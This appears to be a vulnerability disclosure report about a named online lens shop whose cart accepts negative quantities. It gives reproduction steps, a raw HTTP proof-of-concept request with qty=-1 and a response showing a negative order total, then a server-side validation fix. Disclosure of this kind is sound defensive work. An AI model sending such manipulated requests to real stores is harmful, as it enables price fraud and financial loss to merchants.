## Summary
The application at `https://www.lenshub.shop/products/4` accepts negative integer values for the `qty` parameter during product addition to cart. This business logic flaw allows an attacker to manipulate order totals, potentially reducing the final price or causing inventory inconsistencies.

## Steps to Reproduce
1. Navigate to `https://www.lenshub.shop/products/4`
2. Intercept the "Add to Cart" request using a proxy (e.g., Burp Suite)
3. Modify the `qty` parameter to `-1`
4. Forward the request
5. Observe that the cart accepts the negative quantity without validation

## Impact
- **Price manipulation**: Adding a negative quantity can reduce the total order cost, potentially resulting in free or discounted items when combined with positive quantities.
- **Inventory integrity**: Negative quantities may corrupt inventory counts, leading to overselling or stock discrepancies.
- **Financial loss**: Attackers could exploit this to place orders at artificially low prices, causing direct revenue loss.

## Proof of Concept
```http
POST /products/4 HTTP/1.1
Host: www.lenshub.shop
Content-Type: application/x-www-form-urlencoded

product_id=4&qty=-1
```

Response snippet (cart now shows quantity -1):
```json
{
  "cart": {
    "items": [
      {
        "product_id": 4,
        "quantity": -1,
        "price": 29.99
      }
    ],
    "total": -29.99
  }
}
```

## Suggested Fix
Implement server-side validation to ensure the `qty` parameter is a positive integer. Example in Python:
```python
def validate_quantity(qty):
    if not isinstance(qty, int) or qty <= 0:
        raise ValueError("Quantity must be a positive integer")
```

Additionally, enforce client-side validation as a secondary measure.

## Severity Justification
**High** – This vulnerability directly impacts financial transactions and inventory management. An attacker can manipulate order totals without authentication, leading to potential revenue loss and system abuse. No CVSS score is provided as the impact is business logic–specific, but the ease of exploitation and direct financial risk justify a high severity rating.